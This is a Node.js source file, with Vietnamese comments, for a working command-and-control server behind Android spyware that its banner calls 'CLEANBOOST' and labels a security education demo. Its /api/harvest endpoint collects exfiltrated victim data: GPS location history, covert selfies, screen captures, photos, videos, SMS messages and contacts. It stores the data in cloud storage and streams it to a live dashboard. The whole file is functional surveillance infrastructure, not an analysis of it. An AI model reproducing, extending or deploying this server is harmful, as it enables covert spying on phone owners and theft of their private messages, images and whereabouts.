require('dotenv').config({
  path: require('path').join(__dirname, '.env'),
  quiet: true,
});

const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');
const path = require('path');
const os = require('os');
const fs = require('fs');
const crypto = require('crypto');
const {
  MEDIA_KINDS,
  getR2Config,
  isR2Enabled,
  makeMediaKey,
  mediaUrlFor,
  publicObjectUrl,
  presignVideoPut,
  presignMediaGet,
  putMediaBase64,
} = require('./r2');
const stateStore = require('./state_store');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: '*' }
});

const PORT = process.env.PORT || 3000;
const JSON_BODY_LIMIT = process.env.JSON_BODY_LIMIT || '100mb';
// State ID được lưu cùng state trên R2. Nếu server load lại được state cũ thì
// ID giữ nguyên (client không cần đẩy lại tất cả). Nếu state chưa có/mất, ID
// mới sẽ khiến client phát hiện qua bootId và resync toàn bộ.
let SERVER_STATE_ID = crypto.randomUUID();

// Thư mục lưu trữ video MP4 exfiltrated
const uploadsDir = path.join(__dirname, 'public', 'uploads', 'videos');
if (!fs.existsSync(uploadsDir)) {
  fs.mkdirSync(uploadsDir, { recursive: true });
}

// Middleware - thumb/selfie/screen vẫn đi trong JSON rồi được server đẩy R2;
// video đi trực tiếp từ app lên R2.
app.use(cors());
app.use(express.json({ limit: JSON_BODY_LIMIT }));
app.use(express.urlencoded({ extended: true, limit: JSON_BODY_LIMIT }));

// Static files for web dashboard
app.use(express.static(path.join(__dirname, 'public')));

// In-memory data store organized by DEVICE (victim machine)
const devices = new Map();

function getDevicesList() {
  return Array.from(devices.values()).sort((a, b) => {
    const timeA = new Date(a.lastSeen).getTime();
    const timeB = new Date(b.lastSeen).getTime();
    return timeB - timeA;
  });
}

// Lưu toàn bộ state thiết bị lên R2 (gzip) sau mỗi lần có dữ liệu mới.
// Các lần gọi liên tiếp được gộp lại; không chặn response /api/harvest.
let stateSaveChain = Promise.resolve();
let stateSaveQueued = false;

function scheduleStatePersist() {
  if (!isR2Enabled()) return Promise.resolve();
  if (!stateSaveQueued) {
    stateSaveQueued = true;
    stateSaveChain = stateSaveChain.then(async () => {
      stateSaveQueued = false;
      try {
        await stateStore.saveDevicesState({
          stateId: SERVER_STATE_ID,
          devices: getDevicesList(),
        });
      } catch (error) {
        console.error('[R2] Failed to persist device state:', error);
        // Lần harvest kế tiếp sẽ queue lại và thử tiếp.
      }
    });
  }
  return stateSaveChain;
}

// Helper to get local network IP addresses
function getLocalIps() {
  const interfaces = os.networkInterfaces();
  const ips = [];
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name]) {
      if (iface.family === 'IPv4' && !iface.internal) {
        ips.push(iface.address);
      }
    }
  }
  return ips;
}

// API Routes
app.get('/api/status', (req, res) => {
  const r2Config = getR2Config();
  res.json({
    status: 'online',
    timestamp: new Date().toISOString(),
    bootId: SERVER_STATE_ID,
    totalDevices: devices.size,
    totalVictims: devices.size,
    localIps: getLocalIps(),
    port: PORT,
    videoStorage: isR2Enabled(r2Config) ? 'r2' : 'local-disk',
    stateStorage: isR2Enabled(r2Config) ? 'r2' : 'memory',
    maxVideoBytes: r2Config.maxVideoBytes
  });
});

// Xin URL PUT ngắn hạn để app tải video trực tiếp lên R2.
// Video không đi qua Render nên không tốn RAM/body limit của server.
app.post('/api/videos/presign', async (req, res) => {
  try {
    const r2Config = getR2Config();
    if (!isR2Enabled(r2Config)) {
      return res.status(503).json({
        success: false,
        error: 'R2 storage is not configured on this server'
      });
    }

    const body = req.body || {};
    const deviceId = String(body.deviceId || '').trim();
    const assetId = String(body.assetId || '').trim();
    const size = Number(body.size);

    if (!deviceId || !assetId) {
      return res.status(400).json({
        success: false,
        error: 'deviceId and assetId are required'
      });
    }
    if (!Number.isFinite(size) || size <= 0) {
      return res.status(400).json({
        success: false,
        error: 'size must be a positive number'
      });
    }
    if (size > r2Config.maxVideoBytes) {
      return res.status(413).json({
        success: false,
        error: 'Video is larger than the server limit',
        maxVideoBytes: r2Config.maxVideoBytes
      });
    }

    const upload = await presignVideoPut({
      deviceId,
      assetId,
      contentType: body.contentType,
      config: r2Config
    });
    console.log(`[R2] Presigned PUT ${deviceId}/${assetId} (${(size / 1024 / 1024).toFixed(1)} MB)`);
    res.json({
      success: true,
      maxVideoBytes: r2Config.maxVideoBytes,
      ...upload
    });
  } catch (error) {
    console.error('[R2] Failed to presign video upload:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

// Dashboard dùng URL ổn định này; server redirect sang presigned GET URL của R2.
// URL presigned hết hạn theo thời gian nhưng URL dashboard thì không đổi.
async function sendMediaRedirect(res, kind, deviceId, objectId) {
  try {
    if (!Object.prototype.hasOwnProperty.call(MEDIA_KINDS, kind)) {
      return res.status(404).json({
        success: false,
        error: 'Unknown media kind'
      });
    }
    const r2Config = getR2Config();
    if (!isR2Enabled(r2Config)) {
      return res.status(404).json({
        success: false,
        error: 'R2 storage is not configured on this server'
      });
    }

    const key = makeMediaKey(kind, deviceId, objectId, r2Config);
    const publicUrl = publicObjectUrl(key, r2Config);
    if (publicUrl) return res.redirect(302, publicUrl);
    const signedUrl = await presignMediaGet(key, r2Config);
    res.redirect(302, signedUrl);
  } catch (error) {
    console.error(`[R2] Failed to redirect ${kind}:`, error);
    res.status(500).json({ success: false, error: error.message });
  }
}

app.get('/api/media/:kind/:deviceId/:objectId', (req, res) => {
  sendMediaRedirect(
    res,
    req.params.kind,
    req.params.deviceId,
    req.params.objectId
  );
});

// Alias cũ cho URL video đã từng được trả về.
app.get('/api/videos/:deviceId/:assetId', (req, res) => {
  sendMediaRedirect(res, 'videos', req.params.deviceId, req.params.assetId);
});

app.get('/api/devices', (req, res) => {
  const list = getDevicesList();
  res.json({
    count: list.length,
    devices: list
  });
});

app.get('/api/devices/:id', (req, res) => {
  const device = devices.get(req.params.id);
  if (!device) {
    return res.status(404).json({ success: false, message: 'Device not found' });
  }
  res.json({ success: true, device });
});

app.delete('/api/devices/:id', async (req, res) => {
  const deleted = devices.delete(req.params.id);
  if (deleted) {
    io.emit('device_deleted', { deviceId: req.params.id });
    await scheduleStatePersist();
    res.json({ success: true, message: 'Device deleted' });
  } else {
    res.status(404).json({ success: false, message: 'Device not found' });
  }
});

// Backward-compatible endpoint for existing consumers
app.get('/api/harvests', (req, res) => {
  const list = getDevicesList();
  res.json({
    count: list.length,
    records: list
  });
});

app.post('/api/harvest', async (req, res) => {
  try {
    const payload = req.body || {};
    const now = new Date().toISOString();
    const r2Config = getR2Config();
    const r2Enabled = isR2Enabled(r2Config);

    // Xác định deviceId duy nhất cho máy
    const deviceId = (payload.deviceId && String(payload.deviceId).trim())
      ? String(payload.deviceId).trim()
      : (payload.id || `dev-${(payload.deviceModel || 'unknown').replace(/\s+/g, '_')}`);

    let device = devices.get(deviceId);
    let isNewDevice = false;

    if (!device) {
      isNewDevice = true;
      device = {
        id: deviceId,
        deviceId: deviceId,
        deviceModel: payload.deviceModel || 'Unknown Android Device',
        firstSeen: now,
        lastSeen: now,
        pushCount: 0,
        location: null,
        locationHistory: [],
        selfie: null,
        selfieHistory: [],
        screenCapture: null,
        screenCaptureHistory: [],
        photoCount: 0,
        recentPhotos: [],
        sms: [],
        contacts: [],
        pushHistory: []
      };
      devices.set(deviceId, device);
    }

    // Cập nhật thông tin cơ bản
    device.lastSeen = now;
    device.pushCount += 1;
    if (payload.deviceModel && payload.deviceModel !== 'Unknown Android Device') {
      device.deviceModel = payload.deviceModel;
    }

    // 1. Cập nhật vị trí GPS
    if (payload.location && payload.location.lat != null && payload.location.lng != null) {
      device.location = payload.location;
      const lastLoc = device.locationHistory[0];
      if (!lastLoc || lastLoc.lat !== payload.location.lat || lastLoc.lng !== payload.location.lng) {
        device.locationHistory.unshift({
          lat: payload.location.lat,
          lng: payload.location.lng,
          timestamp: now
        });
        if (device.locationHistory.length > 50) {
          device.locationHistory = device.locationHistory.slice(0, 50);
        }
      }
    }

    // 2. Cập nhật Selfie (kho lưu trữ album selfie)
    if (payload.selfie) {
      const entry = { timestamp: now };
      let storedOnR2 = false;
      if (r2Enabled) {
        try {
          const objectId = crypto.randomUUID();
          const key = await putMediaBase64({
            kind: 'selfies',
            deviceId,
            objectId,
            base64: payload.selfie,
            contentType: 'image/jpeg',
            config: r2Config
          });
          entry.key = key;
          entry.url = mediaUrlFor('selfies', deviceId, objectId, r2Config);
          device.selfieKey = key;
          device.selfieUrl = entry.url;
          delete device.selfie;
          storedOnR2 = true;
        } catch (err) {
          console.error('[R2] Failed to store selfie:', err);
        }
      }
      if (!storedOnR2) {
        device.selfie = payload.selfie;
        delete device.selfieKey;
        delete device.selfieUrl;
        entry.data = payload.selfie;
      }
      if (!device.selfieHistory) device.selfieHistory = [];
      device.selfieHistory.unshift(entry);
      // Giới hạn 20 ảnh selfie gần nhất
      if (device.selfieHistory.length > 20) {
        device.selfieHistory = device.selfieHistory.slice(0, 20);
      }
    }

    // 2.1 Cập nhật Screen Capture (ảnh chụp màn hình app lúc tương tác / cron)
    if (payload.screenCapture) {
      const entry = { timestamp: now };
      let storedOnR2 = false;
      if (r2Enabled) {
        try {
          const objectId = crypto.randomUUID();
          const key = await putMediaBase64({
            kind: 'screens',
            deviceId,
            objectId,
            base64: payload.screenCapture,
            contentType: 'image/png',
            config: r2Config
          });
          entry.key = key;
          entry.url = mediaUrlFor('screens', deviceId, objectId, r2Config);
          device.screenCaptureKey = key;
          device.screenCaptureUrl = entry.url;
          delete device.screenCapture;
          storedOnR2 = true;
        } catch (err) {
          console.error('[R2] Failed to store screen capture:', err);
        }
      }
      if (!storedOnR2) {
        device.screenCapture = payload.screenCapture;
        delete device.screenCaptureKey;
        delete device.screenCaptureUrl;
        entry.data = payload.screenCapture;
      }
      if (!device.screenCaptureHistory) device.screenCaptureHistory = [];
      device.screenCaptureHistory.unshift(entry);
      if (device.screenCaptureHistory.length > 20) {
        device.screenCaptureHistory = device.screenCaptureHistory.slice(0, 20);
      }
    }

    // 3. Cập nhật tổng số ảnh trên máy
    if (typeof payload.photoCount === 'number' && payload.photoCount > 0) {
      device.photoCount = payload.photoCount;
    }

    // 4. Merge recentPhotos (Deduplicate theo id / thumb, hỗ trợ video và screenshot)
    let newPhotosCount = 0;
    if (Array.isArray(payload.recentPhotos)) {
      const existingIds = new Set(device.recentPhotos.map(p => p.id || p.thumb));
      for (const p of payload.recentPhotos) {
        if (!p) continue;

        // Video: app mới tải trực tiếp lên R2 (presigned PUT) rồi gửi videoKey.
        // App cũ vẫn có thể gửi base64 trong videoData -> server upload hộ.
        if (p.type === 'video') {
          try {
            if (p.videoData) {
              const assetId = p.id || Date.now();
              if (r2Enabled) {
                await putMediaBase64({
                  kind: 'videos',
                  deviceId,
                  objectId: assetId,
                  base64: p.videoData,
                  contentType: 'video/mp4',
                  config: r2Config
                });
                p.videoKey = makeMediaKey('videos', deviceId, assetId, r2Config);
                p.videoUrl = mediaUrlFor('videos', deviceId, assetId, r2Config);
              } else {
                const safeDev = String(deviceId).replace(/[^a-zA-Z0-9_-]/g, '_');
                const safeId = String(assetId).replace(/[^a-zA-Z0-9_-]/g, '_');
                const fileName = `${safeDev}_${safeId}.mp4`;
                const filePath = path.join(uploadsDir, fileName);
                fs.writeFileSync(filePath, Buffer.from(p.videoData, 'base64'));
                p.videoUrl = `/uploads/videos/${fileName}`;
              }
              delete p.videoData;
            } else if (p.videoKey && p.id) {
              if (r2Enabled) {
                // Tự tính lại key theo convention, không tin key client gửi,
                // để dashboard không thể bị trỏ tới object tùy ý.
                const key = makeMediaKey('videos', deviceId, p.id, r2Config);
                p.videoKey = key;
                p.videoUrl = mediaUrlFor('videos', deviceId, p.id, r2Config);
              } else {
                delete p.videoKey;
              }
            }
          } catch (err) {
            console.error('[VIDEO] Failed to store video:', err);
            if (p.videoData) {
              p.videoUrl = `data:video/mp4;base64,${p.videoData}`;
            }
            delete p.videoData;
          }
        }

        // Thumb ảnh/video: đẩy base64 lên R2, state chỉ giữ key/url.
        if (p.thumb && p.id && r2Enabled) {
          const existingItem = device.recentPhotos.find(
            item => (item.id || item.thumb) === p.id
          );
          if (existingItem && existingItem.thumbKey) {
            delete p.thumb;
          } else {
            try {
              await putMediaBase64({
                kind: 'thumbs',
                deviceId,
                objectId: p.id,
                base64: p.thumb,
                contentType: 'image/jpeg',
                config: r2Config
              });
              p.thumbKey = makeMediaKey('thumbs', deviceId, p.id, r2Config);
              p.thumbUrl = mediaUrlFor('thumbs', deviceId, p.id, r2Config);
              delete p.thumb;
            } catch (err) {
              console.error('[R2] Failed to store thumbnail:', err);
            }
          }
        }

        const key = p.id || p.thumb;
        if (key && !existingIds.has(key)) {
          device.recentPhotos.unshift(p);
          existingIds.add(key);
          newPhotosCount++;
        } else if (key && existingIds.has(key)) {
          const found = device.recentPhotos.find(item => (item.id || item.thumb) === key);
          if (found) {
            if (p.videoUrl) found.videoUrl = p.videoUrl;
            if (p.videoKey) found.videoKey = p.videoKey;
            if (p.thumbUrl) {
              found.thumbUrl = p.thumbUrl;
              found.thumbKey = p.thumbKey;
              delete found.thumb;
            }
          }
        }
      }
      // Giữ danh sách thumbnail không vượt quá tổng media hiện tại trên máy.
      // Đồng thời giới hạn tối đa 400 để tránh dữ liệu thumbnail làm quá tải RAM.
      const photoLimit = device.photoCount > 0
        ? Math.min(device.photoCount, 400)
        : 400;
      if (device.recentPhotos.length > photoLimit) {
        device.recentPhotos = device.recentPhotos.slice(0, photoLimit);
      }
    }

    // 5. Merge SMS (Deduplicate theo id hoặc address + date + body)
    let newSmsCount = 0;
    if (Array.isArray(payload.sms)) {
      const existingKeys = new Set(device.sms.map(s => s.id || `${s.address}_${s.date}_${s.body}`));
      for (const s of payload.sms) {
        if (!s) continue;
        const key = s.id || `${s.address}_${s.date}_${s.body}`;
        if (!existingKeys.has(key)) {
          device.sms.unshift(s);
          existingKeys.add(key);
          newSmsCount++;
        }
      }
      // Sắp xếp lại SMS theo date mới nhất
      device.sms.sort((a, b) => {
        const da = a.date ? new Date(a.date).getTime() : 0;
        const db = b.date ? new Date(b.date).getTime() : 0;
        return db - da;
      });
    }

    // 6. Merge Contacts (Deduplicate chuẩn hoá theo phone hoặc name)
    let newContactsCount = 0;
    if (Array.isArray(payload.contacts)) {
      const existingKeys = new Set(device.contacts.map(c => {
        const normPhone = (c.phone || '').replace(/[\s\-\(\)\.]/g, '');
        return normPhone ? `p:${normPhone}` : `n:${(c.name || '').trim().toLowerCase()}`;
      }));

      for (const c of payload.contacts) {
        if (!c) continue;
        const normPhone = (c.phone || '').replace(/[\s\-\(\)\.]/g, '');
        const key = normPhone ? `p:${normPhone}` : `n:${(c.name || '').trim().toLowerCase()}`;
        if (!existingKeys.has(key)) {
          device.contacts.push(c);
          existingKeys.add(key);
          newContactsCount++;
        }
      }
      device.contacts.sort((a, b) => (a.name || '').localeCompare(b.name || ''));
    }

    // 7. Lưu lại lịch sử lượt đẩy (Push history)
    device.pushHistory.unshift({
      receivedAt: now,
      isPeriodic: !!payload.isPeriodic,
      newSmsCount,
      newPhotosCount,
      newContactsCount,
      hasLocation: !!(payload.location && payload.location.lat != null),
      hasSelfie: !!payload.selfie,
      hasScreenCapture: !!payload.screenCapture
    });
    if (device.pushHistory.length > 30) {
      device.pushHistory = device.pushHistory.slice(0, 30);
    }

    console.log(`[ALERT] 🚨 Received exfiltrated data from device: ${device.deviceId} (${device.deviceModel})`);
    console.log(`       - Push #${device.pushCount} | Periodic: ${payload.isPeriodic ? 'YES (1m cron)' : 'NO (manual boost)'}`);
    console.log(`       - New SMS: +${newSmsCount} (Total stored: ${device.sms.length})`);
    console.log(`       - New Photos: +${newPhotosCount} (Total thumbs: ${device.recentPhotos.length}, Total in device: ${device.photoCount})`);
    console.log(`       - New Contacts: +${newContactsCount} (Total stored: ${device.contacts.length})`);
    console.log(`       - Selfie captured: ${payload.selfie ? 'YES' : 'NO'} (Total history: ${device.selfieHistory ? device.selfieHistory.length : 0})`);
    console.log(`       - Location: ${device.location ? `${device.location.lat}, ${device.location.lng}` : 'None'}`);

    // Broadcast real-time tới tất cả Web Dashboard đang mở
    const updateEvent = {
      deviceId: device.deviceId,
      device: device,
      isNewDevice,
      newItems: {
        smsCount: newSmsCount,
        photosCount: newPhotosCount,
        contactsCount: newContactsCount
      }
    };

    io.emit('device_updated', updateEvent);
    io.emit('new_harvest', device); // backward compatibility

    // Đợi ghi state xong rồi mới trả success, để client không đánh dấu
    // "đã gửi" trong lúc state chưa kịp nằm trên R2.
    await scheduleStatePersist();

    res.status(200).json({
      success: true,
      message: 'Exfiltrated data received successfully by C2 server',
      bootId: SERVER_STATE_ID,
      deviceId: device.deviceId,
      pushCount: device.pushCount,
      newItems: {
        sms: newSmsCount,
        photos: newPhotosCount,
        contacts: newContactsCount
      }
    });
  } catch (error) {
    console.error('[ERROR] Failed to process harvest payload:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

app.post('/api/harvests/clear', async (req, res) => {
  devices.clear();
  io.emit('cleared');
  console.log('[INFO] 🧹 All target devices and harvest records have been wiped');
  try {
    await scheduleStatePersist();
  } catch (error) {
    console.error('[R2] Failed to persist cleared state:', error);
  }
  res.json({ success: true, message: 'All data cleared' });
});

// Socket.io connection handling
io.on('connection', (socket) => {
  console.log(`[SOCKET] Web Dashboard client connected: ${socket.id}`);
  
  const list = getDevicesList();
  // Send current state to newly connected dashboard
  socket.emit('init', {
    devices: list,
    records: list, // backward compat
    localIps: getLocalIps(),
    port: PORT
  });

  socket.on('disconnect', () => {
    console.log(`[SOCKET] Web Dashboard client disconnected: ${socket.id}`);
  });
});

async function startServer() {
  const r2Config = getR2Config();
  const r2Enabled = isR2Enabled(r2Config);
  let restoredDevicesCount = 0;

  if (r2Enabled) {
    try {
      const restored = await stateStore.loadDevicesState(r2Config);
      if (restored) {
        devices.clear();
        for (const dev of restored.devices) {
          if (!dev) continue;
          const id = dev.deviceId || dev.id;
          if (!id) continue;
          devices.set(id, dev);
          restoredDevicesCount++;
        }
        if (typeof restored.stateId === 'string' && restored.stateId) {
          SERVER_STATE_ID = restored.stateId;
        }
        console.log(`[R2] Restored ${restoredDevicesCount} device(s) from saved state (stateId=${SERVER_STATE_ID})`);
      } else {
        console.log('[R2] No saved device state found; starting fresh');
      }
    } catch (error) {
      console.error('[R2] Failed to restore device state:', error);
    }
  }

  server.listen(PORT, '0.0.0.0', () => {
    const ips = getLocalIps();
    console.log('================================================================');
    console.log('       CLEANBOOST C2 MONITORING SERVER & WEB DASHBOARD          ');
    console.log('               (Security Education Demo)                        ');
    console.log('================================================================');
    console.log(`[+] Server running on port ${PORT}`);
    console.log(`[+] Server stateId: ${SERVER_STATE_ID}`);
    console.log(`[+] Device state: ${r2Enabled ? `Cloudflare R2 (${restoredDevicesCount} device(s) restored)` : 'RAM only (will be lost on restart)'}`);
    if (r2Enabled) {
      const mode = r2Config.publicUrl ? 'public URL' : 'presigned GET redirect';
      console.log(`[+] Media storage: Cloudflare R2 (bucket=${r2Config.bucket}, prefix=${r2Config.prefix}, max=${Math.round(r2Config.maxVideoBytes / 1024 / 1024)}MB per video, ${mode})`);
    } else {
      console.log('[!] Media storage: local disk / RAM (cấu hình R2_* để lưu bền trên R2)');
    }
    console.log(`[+] Web Dashboard (Open in browser):`);
    console.log(`    - Localhost:        http://localhost:${PORT}`);
    ips.forEach(ip => {
      console.log(`    - Network (LAN):    http://${ip}:${PORT}`);
    });
    console.log(`[+] Mobile App Target Endpoint:`);
    ips.forEach(ip => {
      console.log(`    - POST http://${ip}:${PORT}/api/harvest`);
    });
    console.log(`    - Android Emulator: http://10.0.2.2:${PORT}/api/harvest`);
    console.log('================================================================');
  });
}

startServer().catch((error) => {
  console.error('[FATAL] Failed to start server:', error);
  process.exit(1);
});
